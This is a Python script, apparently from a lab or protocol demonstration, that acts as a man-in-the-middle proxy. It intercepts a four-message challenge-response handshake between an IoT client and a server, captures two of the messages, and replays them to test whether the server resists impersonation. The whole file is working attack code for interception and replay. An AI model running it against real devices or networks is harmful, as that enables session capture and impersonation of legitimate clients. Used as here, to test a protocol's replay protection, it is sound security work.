import socket
import time
from network_utils import from_json, to_json

# Configuration
REAL_SERVER_HOST = 'real-iot-server'
REAL_SERVER_PORT = 5000
LISTEN_PORT = 5000

class Colors:
    YELLOW = '\033[93m'
    RESET = '\033[0m'

def log(tag, msg):
    print(f"{Colors.YELLOW}[ATTACKER::{tag}] {msg}{Colors.RESET}", flush=True)

def run_replay_attack(captured_m1, captured_m3):
    print(f"\n{Colors.YELLOW}{'!'*60}{Colors.RESET}")
    log("REPLAY", "Initiating Phase 2: Impersonation Attack...")
    
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        sock.connect((REAL_SERVER_HOST, REAL_SERVER_PORT))
        
        # 1. Replay M1
        log("REPLAY", f"Replaying captured M1...")
        sock.sendall(to_json(captured_m1))
        
        # 2. Receive NEW M2
        data = sock.recv(4096)
        m2_new = from_json(data)
        log("REPLAY", f"Received NEW Challenge C1 from server")

        # 3. Replay OLD M3
        log("REPLAY", "Replaying OLD captured M3...")
        sock.sendall(to_json(captured_m3))
        
        # 4. Check Result
        sock.settimeout(3)
        try:
            data = sock.recv(4096)
            if not data:
                 log("RESULT", "✓ Attack FAILED: Server closed connection (Protected).")
            else:
                 log("RESULT", "✗ Attack SUCCEEDED (This would be bad!)")
        except socket.timeout:
            log("RESULT", "✓ Attack FAILED: Server timed out (Protected).")
            
    except Exception as e:
        log("ERROR", f"{e}")
    finally:
        sock.close()
        print(f"{Colors.YELLOW}{'!'*60}{Colors.RESET}\n")

def handle_victim(client_sock):
    server_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_sock.connect((REAL_SERVER_HOST, REAL_SERVER_PORT))
    
    captured_m1 = None
    captured_m3 = None

    try:
        # Step 1: M1
        data = client_sock.recv(4096)
        captured_m1 = from_json(data)
        log("MITM", "Intercepted M1 (Connection Request)")
        server_sock.sendall(data)

        # Step 2: M2
        data = server_sock.recv(4096)
        log("MITM", "Intercepted M2 (Challenge C1)")
        client_sock.sendall(data)

        # Step 3: M3
        data = client_sock.recv(4096)
        captured_m3 = from_json(data)
        log("MITM", "Intercepted M3 (Encrypted Response)")
        server_sock.sendall(data)

        # Step 4: M4
        data = server_sock.recv(4096)
        log("MITM", "Intercepted M4. Forwarding to victim.")
        client_sock.sendall(data)
        
    finally:
        client_sock.close()
        server_sock.close()
        log("MITM", "Session captured.")

    # Launch Replay Attack
    time.sleep(2)
    if captured_m1 and captured_m3:
        run_replay_attack(captured_m1, captured_m3)

if __name__ == "__main__":
    log("MAIN", f"Malicious Proxy listening on port {LISTEN_PORT}...")
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.bind(('0.0.0.0', LISTEN_PORT))
    sock.listen(1)
    
    conn, addr = sock.accept()
    log("MAIN", f"Victim connected: {addr}")
    handle_victim(conn)
